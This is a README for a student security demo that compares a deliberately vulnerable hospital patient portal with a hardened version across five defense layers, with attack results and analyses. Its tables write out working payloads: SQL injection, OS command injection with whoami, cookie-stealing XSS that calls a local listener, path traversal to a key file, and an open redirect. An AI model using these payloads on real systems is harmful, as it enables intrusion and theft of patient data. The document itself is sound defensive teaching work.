# St Aurelia Patient Portal: attack and defense demo (A2)

A small hospital patient portal (Flask + SQLite) that runs in two modes:

* **vulnerable**: all defensive layers off. Four real vulnerabilities can be exploited.
* **secure**: five defense-in-depth layers (L1 to L5) on. The same payloads are blocked, neutralised or logged.

`attacks.py` fires every payload at both modes and prints a results table that can go straight into Section 4 of the report.

> **Localhost only.** The server binds to `127.0.0.1` and `attacks.py` refuses any other host. Never deploy vulnerable mode, and never point the attack script at a system you do not own. All patients and numbers are fictional.

> **AI assistance.** The code in this folder was written with the help of an AI assistant (Claude, Anthropic) and was reviewed, run and tested by the student. This is declared in the AI usage form and in Appendix D of the report.

---

## 1. Setup (once)

Needs Python 3.10 or newer.

**Windows (PowerShell or cmd)**
```bat
cd a2-demo
py -3 -m venv venv
venv\Scripts\activate
pip install -r requirements.txt
```

**macOS / Linux**
```bash
cd a2-demo
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
```

## 2. Run everything with one command

```bash
python attacks.py              # starts both servers, runs TC1-TC15, prints the table, stops the servers
python attacks.py --ablation   # same, then re-runs secure mode with layers switched off
python analysis/layer_sweep.py # all 32 layer combinations: depth per attack + Shapley value per layer (~2 min)
python analysis/variants.py    # 42 payload variants + 26 legitimate inputs: prevention, detection, false positives (~1 min)
python analysis/timing.py      # username enumeration through login timing, before/after the fix (~20 s)
```
On Windows you can also double-click `run_attacks.bat`.

Output files (for the report):

| File | Use |
|---|---|
| `results/test_results.md` / `.csv` | Table 4 (attack test results) incl. log evidence and latency overhead |
| `results/ablation.md` | Proof of defense in depth: which layer still stops each attack when another one is removed |
| `logs/security_5002.log` | JSON-lines security log of the secure server (L5 evidence), hash-chained; check it with `python tools/verify_log.py --tamper-test` |

## 3. Run the servers yourself (for the live browser demo)

Two terminals, or double-click `start_servers.bat` on Windows:
```bash
python app.py --mode vulnerable          # http://127.0.0.1:5001  (red banner)
python app.py --mode secure              # http://127.0.0.1:5002  (green banner)
python app.py --mode secure --port 5003 --disable L3   # optional: one layer off (orange banner)
```
The secure terminal prints every security event in colour as it happens (yellow = blocked, cyan = detected, red = alert). To fire the scripted attacks at these running servers use `python attacks.py --attach`.

The database is rebuilt every time a server starts, so each demo begins from the same state. After `attacks.py` has run the brute-force test, the secure server refuses logins from your machine for 60 seconds (that is the rate limit working), so wait a minute before logging in by hand.

### Demo accounts

| User | Password | Role | Owns |
|---|---|---|---|
| dr_tran | tran123 | doctor | patients P001 Alice, P003 Chloe |
| dr_patel | patel123 | doctor | patients P002 Bob, P004 Dana |
| alice | alice123 | patient | record /records/1 |
| bob | bob123 | patient | record /records/2 |

In secure mode the two doctors also need a one-time code (TOTP, the L3 second factor). Run `python tools/totp_code.py dr_tran` in another terminal to see the current code; it stands in for the doctor's authenticator app. The tool also prints an `otpauth://` URI you can add to a real authenticator app on your phone. A wrong code counts towards the same lockout as a wrong password.

### Payloads to type in the browser

TC8 (`x' OR name LIKE '%` in the search box) shows a payload that passes the L1 blocklist and is stopped only by L3.

TC9 (stolen password): sign in as `dr_tran / tran123` on both servers. The vulnerable portal opens the dashboard; the secure portal asks for the one-time code, and a guessed code is rejected and logged.


| # | Attack | Log in as | Where | Payload | Vulnerable result |
|---|---|---|---|---|---|
| A1 | SQL injection | dr_tran | Search patients | `' OR '1'='1' --` | Shows Dr Patel's patients too |
| A1 | SQL injection (UNION) | dr_tran | Search patients | `x' UNION SELECT id, username, password, role, display_name FROM users --` | Lists every username and plaintext password |
| A2 | OS command injection | dr_tran | Export lab results | `P001 & echo CMD_INJECTION_OK & whoami` | Server prints the OS account it runs as |
| A3 | Stored XSS | alice, then dr_tran | Alice's record, "Add a note" | `<script>alert('Stolen: ' + document.cookie)</script>` | Popup with the doctor's session cookie when Dr Tran opens /records/1 |
| A4 | IDOR | alice | Address bar | `http://127.0.0.1:5001/records/2` | Alice sees Bob's diagnosis and Medicare number |
| A7 | Path traversal | dr_tran | Export page, "Download" box | `../data/pii.key` | Downloads the AES key that protects Medicare numbers and diagnoses |
| A8 | Username enumeration | anyone | Login form | `dr_patel` / `x`, then `dr_nobody` / `x` | "Wrong password." vs "No account with that username." |

Three further probes are not demonstrated as attacks. Each one stresses a single layer and feeds the analyses in section 9 (test cases TC11, TC12, TC14):

| # | Attack | Log in as | Where | Payload | Vulnerable result |
|---|---|---|---|---|---|
| P1 | Mass assignment | alice | Profile form (browser dev tools: add an input `role` = `doctor`) | `role=doctor` | Alice becomes a doctor; Search and Export appear |
| P2 | Open redirect | anyone | Address bar | `http://127.0.0.1:5001/login?next=https://evil.example/` | After a real login the browser goes to evil.example |
| P3 | Clickjacking | alice | `curl -I http://127.0.0.1:5001/records/1` | - | No X-Frame-Options / frame-ancestors header |

`&` chains commands in both Windows `cmd` and Unix `sh`, so the A2 payload works on either OS.

## 4. Defense-in-depth layers and where they are in the code

| Layer | Controls | Code |
|---|---|---|
| L1 Perimeter | Rate limit (600 req/min/IP, 5 failed logins/min/IP), security headers (X-Frame-Options, nosniff, Referrer-Policy, Cache-Control no-store), HttpOnly + SameSite=Strict session cookie, WAF-style blocklist for SQL, shell and `../` patterns | `layers.py` (`RateLimiter`, `SECURITY_HEADERS`, `waf_check`), `app.py` `pipeline()` |
| L2 Presentation | Jinja2 auto-escaping of notes, Content-Security-Policy (`script-src 'self'`), CSRF token on every POST | `templates/record.html`, `layers.py` (`CSP`, `csrf_token`, `csrf_valid`) |
| L3 Application | Allowlist validation, parameterised SQL, `subprocess.run([...], shell=False)`, authorisation check on records/notes/export/download, TOTP second factor (RFC 6238) for doctor accounts, export file-name allowlist + stay-inside-folder check, profile field allowlist, same-site-only login redirects, one login error message + dummy hash for unknown usernames | `app.py` routes `search`, `export`, `download_export`, `record`, `add_note`, `profile`, `login`, `mfa`, `safe_next()`, `can_access_patient()`; `otp.py` |
| L4 Data | Read-only, least-privilege DB connection for search (SQLite authorizer allows only the 6 directory columns), AES-256-GCM encryption of Medicare number and diagnosis (patient id as associated data), scrypt password hashes (Werkzeug default) | `db.py` (`connect_search_readonly`, `PIICipher`, `init_db`) |
| L5 Monitoring | JSON-lines security log with an HMAC-SHA256 hash chain (editing, deleting or reordering a line is detected), coloured console alerts, ATTACK_CAMPAIGN alert at 3+ events from one IP in 60 s, IDOR, path traversal, privilege-escalation, open-redirect, unknown-username and password-only doctor login detection that work even if L3 fails | `layers.py` (`SecurityMonitor`, `verify_chain`), `tools/verify_log.py`, `*_SUSPECTED` / `PRIVILEGED_LOGIN_WITHOUT_MFA` events in `app.py` |

Every control is wrapped in `if layers.on("Lx")`, so the report can show the vulnerable and secure lines side by side, and `--disable` can prove each layer's contribution.

## 5. Results from a test run

Run on 22 Dec 2026 (Linux, Python 3.13). Latency varies between runs and machines. TC7 locks out after fewer guesses because the earlier tests (TC9's wrong one-time code, TC13's probes) already used part of the limit of 5 failed logins per minute per IP.

| Test | Attack | Payload | Vulnerable mode | Secure mode | Blocking layer(s) | Logged by |
|---|---|---|---|---|---|---|
| TC1 | A1 SQLi (tautology) | `' OR '1'='1' --` | EXPLOITED: listed another doctor's patients (Bob Nguyen, Dana Lee) | BLOCKED: HTTP 403, no extra rows | L1 | - |
| TC2 | A1 SQLi (UNION) | `x' UNION SELECT id, username, password, role, display_name FROM users --` | EXPLOITED: dumped users table: usernames + plaintext passwords | BLOCKED: HTTP 403, users table not returned | L1 | - |
| TC3 | A2 OS command inj. | `P001 & echo CMD_INJECTION_OK & whoami` | EXPLOITED: server ran attacker command (whoami -> root) | BLOCKED: HTTP 403, command not executed | L1 | L5 |
| TC4 | A3 Stored XSS | `<script>fetch('http://127.0.0.1:9999/steal?c='+document.cookie)</script>` | EXPLOITED: script runs in the doctor's browser | BLOCKED: note rejected, HTTP 400 | L3 | L5 |
| TC5 | A4 IDOR | `GET /records/2 as alice (owns /records/1)` | EXPLOITED: Alice read Bob's record (diagnosis visible) | BLOCKED: HTTP 403 | L3 | - |
| TC6 | A5 CSRF | `Forged by evil.example (POST, no token)` | EXPLOITED: note saved without a CSRF token | BLOCKED: HTTP 400, note not saved | L2 | - |
| TC7 | A6 Brute force | `8 wrong passwords for dr_tran` | EXPLOITED: 8 password guesses accepted with no throttling | BLOCKED: locked out after 2 more guesses (HTTP 429; limit is 5 failed logins per IP per minute, shared with the earlier tests) | L1 | L5 |
| TC8 | A1 SQLi (WAF bypass) | `x' OR name LIKE '%` | EXPLOITED: listed another doctor's patients despite the WAF | BLOCKED: HTTP 400, no extra rows | L3 | L5 |
| TC9 | A6 Stolen password | `dr_tran / tran123 (leaked), no phone` | EXPLOITED: signed in as Dr Tran with the password alone | BLOCKED: password accepted, but the one-time code was required and the guess failed | L3 | - |
| TC10 | A7 Path traversal | `../data/pii.key` | EXPLOITED: downloaded data/pii.key (256-bit AES key for the encrypted Medicare numbers and diagnoses) | BLOCKED: HTTP 403, key file not returned | L1 | - |
| TC11 | P1 Mass assignment | `POST /profile display_name=...&role=doctor` | EXPLOITED: patient alice set her own role to doctor; doctor-only pages (search, export) now open | BLOCKED: role unchanged, doctor pages still HTTP 403 | L3 | L5 |
| TC12 | P2 Open redirect | `https://evil.example/portal-login` | EXPLOITED: after a real login the portal redirected to https://evil.example/portal-login | BLOCKED: redirected to /dashboard on the portal itself | L3 | L5 |
| TC13 | A8 Username enum. | `dr_patel vs dr_nobody, wrong password` | EXPLOITED: different messages: 'No account with that username.' vs 'Wrong password.' | BLOCKED: same message and similar time (128 vs 101 ms) | L3 | L5 |
| TC14 | P3 Clickjacking | `<iframe src=/records/1> on evil.example` | EXPLOITED: no X-Frame-Options or frame-ancestors: the record page can be framed under a fake button | BLOCKED: browser refuses to frame it (X-Frame-Options: DENY, CSP frame-ancestors 'none') | L1, L2 | - |
| TC15 | Chain XSS>hijack>RCE | `note script -> doctor cookie -> /export` | EXPLOITED: all 4 steps: patient note -> doctor cookie -> replayed session (MFA skipped) -> command ran on the server | BLOCKED: broken at step 1/4: note with script rejected (HTTP 400) | L3 | L5 |

Median latency of a normal search request (40 requests): vulnerable 2.7 ms, secure 4.5 ms, overhead +1.8 ms.

Security log integrity (L5 hash chain): 43 entries, chain intact. After changing the user name on one blocked event: detected (line 3 (SQLI_PATTERN): MAC mismatch - this line was edited).

Layer ablation (`python attacks.py --ablation`):

| Test | All layers on | L1 off | L2 off | L3 off | L4 off | L5 off | L1+L3 off |
|---|---|---|---|---|---|---|---|
| TC1 A1 SQLi (tautology) | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC2 A1 SQLi (UNION) | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | BLOCKED L4 |
| TC3 A2 OS command inj. | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC4 A3 Stored XSS | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | NEUTRAL L2 | BLOCKED L3 | BLOCKED (no log) | NEUTRAL L2 |
| TC5 A4 IDOR | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC6 A5 CSRF | BLOCKED L2 | BLOCKED L2 | EXPLOIT | BLOCKED L2 | BLOCKED L2 | BLOCKED (no log) | BLOCKED L2 |
| TC7 A6 Brute force | BLOCKED L1 | EXPLOIT (det L5) | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC8 A1 SQLi (WAF bypass) | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC9 A6 Stolen password | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC10 A7 Path traversal | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC11 P1 Mass assignment | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC12 P2 Open redirect | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC13 A8 Username enum. | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) |
| TC14 P3 Clickjacking | BLOCKED L1,L2 | BLOCKED L2 | BLOCKED L1 | BLOCKED L1,L2 | BLOCKED L1,L2 | BLOCKED L1,L2 | BLOCKED L2 |
| TC15 Chain XSS>hijack>RCE | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | BLOCKED L2 | BLOCKED L3 | BLOCKED (no log) | BLOCKED L2 |

BLOCKED Lx = stopped first by layer x; NEUTRAL = stored but rendered harmless; EXPLOIT (det L5) = attack worked but monitoring raised an alert; (no log) = blocked but L5 is off, so nothing records which layer stopped it.
TC6 with L2 off: a real browser would still refuse to send the Strict SameSite cookie cross-site (L1); this script cannot simulate a browser, so it reports the worst case.

What the ablation shows: removing one layer never makes an attack succeed silently, but eight test cases (IDOR, CSRF, brute force, the WAF bypass, stolen password, mass assignment, open redirect, username enumeration) are stopped by exactly one preventive layer. `analysis/layer_sweep.py` measures this over all 32 combinations (section 9).

## 6. Suggested 6 to 7 minute demo

Start both servers (`start_servers.bat`) and run `run_analysis.bat` once before recording, so the charts exist. Keep the secure terminal visible on one side of the screen. The before/after part is kept short: it is the evidence, while the analyses are the contribution.

| Time | What to show |
|---|---|
| 0:00 to 1:20 | Slides: why healthcare, the eight attacks (A1-A8), the three probes and the five layers |
| 1:20 to 1:50 | A4 IDOR, before then after |
| 1:50 to 2:50 | TC15 attack chain on 5001: script note, doctor's cookie, replayed session skips MFA, `P001 & whoami` on Export. On 5002 the note is refused at step 1 |
| 2:50 to 3:20 | A7 path traversal: `../data/pii.key` in the Download box on 5001 shows the AES key; 403 on 5002 |
| 3:20 to 3:50 | `python attacks.py --attach`: 15/15 exploited vs 15/15 stopped, log chain intact |
| 3:50 to 6:05 | The three analyses: `charts/shapley.png` + depth table, `charts/variant_coverage.png`, `charts/timing_enumeration.png` |
| 6:05 to 6:45 | Limits and lessons: eight attacks rely on one preventive layer, the WAF is noise reduction, allowlists reject real names, one layer (scrypt) opened a hole another (L3) had to close |

## 7. Files

```
a2-demo/
  app.py               Flask app, routes, vulnerable vs secure code paths
  layers.py            L1, L2 and L5 controls (rate limit, headers, WAF, CSP, CSRF, monitor)
  otp.py               TOTP second factor (RFC 6238, standard library only)
  db.py                schema, seed data, AES-GCM field encryption, least-privilege connection (L4)
  tools/export_labs.py the lab export tool called by /export (A2 target)
  tools/totp_code.py   prints the current one-time code for a doctor (stands in for the phone)
  tools/verify_log.py  checks the security log's hash chain; --tamper-test edits a copy to show detection
  templates/, static/  HTML and CSS (no inline scripts, so the CSP can be strict)
  attacks.py           automated attack runner and results table (TC1-TC15)
  analysis/            layer_sweep.py (32 combinations, Shapley), variants.py (payload variants,
                       false positives), timing.py (username enumeration by timing), charts.py
  charts/              PNG figures written by the analysis scripts
  start_servers.bat, run_attacks.bat, run_analysis.bat   Windows shortcuts
  THREAT_MODEL.md      DFD elements, flows, trust boundaries, STRIDE table, coverage matrix
```
Generated at run time (safe to delete): `data/` (databases, demo AES key and log key), `logs/`, `exports/`, `results/`.

## 8. Baseline comparison

`python baseline/run_baselines.py . baseline/baseline_results.json` replays TC1-TC15 against five configurations (no defence, WAF only, WAF + monitoring, secure code only, full DiD). Summary in `baseline/baseline_results.md`.

| Test | No defence (vulnerable) | WAF only (L1) | WAF + monitoring (L1+L5) | Secure code only (L3) | Full DiD (L1-L5) |
|---|---|---|---|---|---|
| TC1 A1 SQLi (tautology) | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC2 A1 SQLi (UNION) | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC3 A2 OS command inj. | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC4 A3 Stored XSS | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC5 A4 IDOR | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC6 A5 CSRF | EXPLOITED | EXPLOITED | EXPLOITED | EXPLOITED | BLOCKED L2 |
| TC7 A6 Brute force | EXPLOITED | BLOCKED | BLOCKED L1 | EXPLOITED | BLOCKED L1 |
| TC8 A1 SQLi (WAF bypass) | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC9 A6 Stolen password | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC10 A7 Path traversal | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC11 P1 Mass assignment | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC12 P2 Open redirect | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC13 A8 Username enum. | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED L3 | BLOCKED L3 |
| TC14 P3 Clickjacking | EXPLOITED | BLOCKED L1 | BLOCKED L1 | EXPLOITED | BLOCKED L1, L2 |
| TC15 Chain XSS>hijack>RCE | EXPLOITED | BLOCKED L1 | BLOCKED L1 | BLOCKED | BLOCKED L3 |
| **Stopped** | **0/15** | **7/15** | **7/15** | **12/15** | **15/15** |

## 9. Analyses beyond the test cases

These go past "does the demo payload work before and not after" and measure the layers themselves.

| Script | Question it answers | Output |
|---|---|---|
| `analysis/layer_sweep.py` | Run all 15 test cases against all 2^5 = 32 layer combinations. How many layers must fail before each attack works (depth)? Which single layers stop it? What is each layer's fair share of the protection (exact Shapley value, plain, risk-weighted, and counting detection)? | `results/layer_sweep.md/.csv`, `charts/shapley.png` |
| `analysis/variants.py` | Do the layers hold against 42 payload variants (encodings, case tricks, comment-free SQLi, blind SQLi, absolute paths, uncommon XSS events), not just one payload? How many of 26 legitimate inputs (O'Brien, Nguyễn, "BP < 140/90") does each layer wrongly block, and how many false alarms does L5 raise? | `results/variant_coverage.md/.csv`, `charts/variant_coverage.png` |
| `analysis/timing.py` | Does scrypt hashing (L4) leak which usernames exist through login time, and does the L3 dummy-hash fix close it? Medians, Cohen's d, Mann-Whitney U, attacker accuracy. | `results/timing_enumeration.md`, `charts/timing_enumeration.png` |

Charts need `pip install -r requirements-analysis.txt` (matplotlib); the tables are written without it.

Headline results from the run on 22 Dec 2026:

- **Depth:** 8 of 15 attacks are stopped by only one preventive layer (depth 1). Counting L5, every attack except CSRF (TC6) needs at least two layers to fail before it succeeds without an alert; CSRF has no detective back-up at all.
- **Shapley share of attacks stopped:** L3 58%, L1 24%, L2 16%, L4 2%, L5 0%. Counting detection as well, L5 rises to 37%.
- **Variants:** the L1 blocklist stops 62% of the 42 live variants (0% of XSS, because it skips free-text fields); L3 alone stops 100%; L5 alone detects 39 of 42.
- **False positives:** L3 wrongly rejects 6 of 26 legitimate inputs (Nguyễn, José, St. John, "x<y", a link in angle brackets); the WAF blocks a normal `next=/search?q=Chloe&page=2`; L5 raises 3 false alarms (O'Brien, D'Souza, "onset =").
- **Timing:** before the fix a real username takes 86-102 ms and a fake one 3-4 ms (attacker accuracy 100%); after the dummy-hash fix the gap is within noise (accuracy 45-57%, a coin toss).

### Repeatability (re-run from a clean clone, 22 Dec 2026, same Linux VM)

| What | Runs | Result | Varies? |
|---|---|---|---|
| `attacks.py` outcomes | 4 | 15/15 exploited, 15/15 stopped, same blocking layer each time | no |
| Search latency overhead, quick check in `attacks.py` (40 requests, no warm-up, right after the attacks) | 4 | +1.7 to +2.1 ms (vulnerable 2.6-2.8 ms, secure 4.4-4.9 ms) | yes, timing noise |
| Overhead, controlled benchmark (`a2/evaluation/bench_overhead.py`: fresh server, 5 warm-up + 30 measured runs of 10 requests) | 30 | search +0.28 ms (95% CI 0.20-0.37), record view +0.16 ms (CI 0.08-0.24), login 7.6 -> 108 ms (scrypt + second factor) | small; use these figures in the report |
| `attacks.py --ablation`, `baseline/run_baselines.py` | 2 | identical tables | no |
| `baseline/repeat_baselines.py 10` (5 configurations x 15 tests x 10 runs) | 10 | 750/750 outcomes identical | no |
| `analysis/layer_sweep.py` (32 x 15 outcomes) | 3 | identical CSV, so identical depth and Shapley values | no |
| `analysis/variants.py` | 3 | identical tables | no |
| `analysis/timing.py`, before fix | 7 | real 86-102 ms, fake 3-4 ms, Cohen's d 10.7-19.5, attacker accuracy 100% every run | size of the gap varies, conclusion does not |
| `analysis/timing.py`, after fix | 7 | difference -4 to +3 ms, Mann-Whitney p 0.14-0.95, attacker accuracy 45-57% | yes, around chance |

Caveats: the Mann-Whitney p of 1.4e-14 before the fix is the smallest value the normal approximation gives when the two groups do not overlap at all (n = 40 each), so report it as p < 10^-13. Timing and latency depend on the machine; on Windows, four variants marked "sh only" do not run and are left out of the denominators automatically, so the variant percentages can differ slightly there.
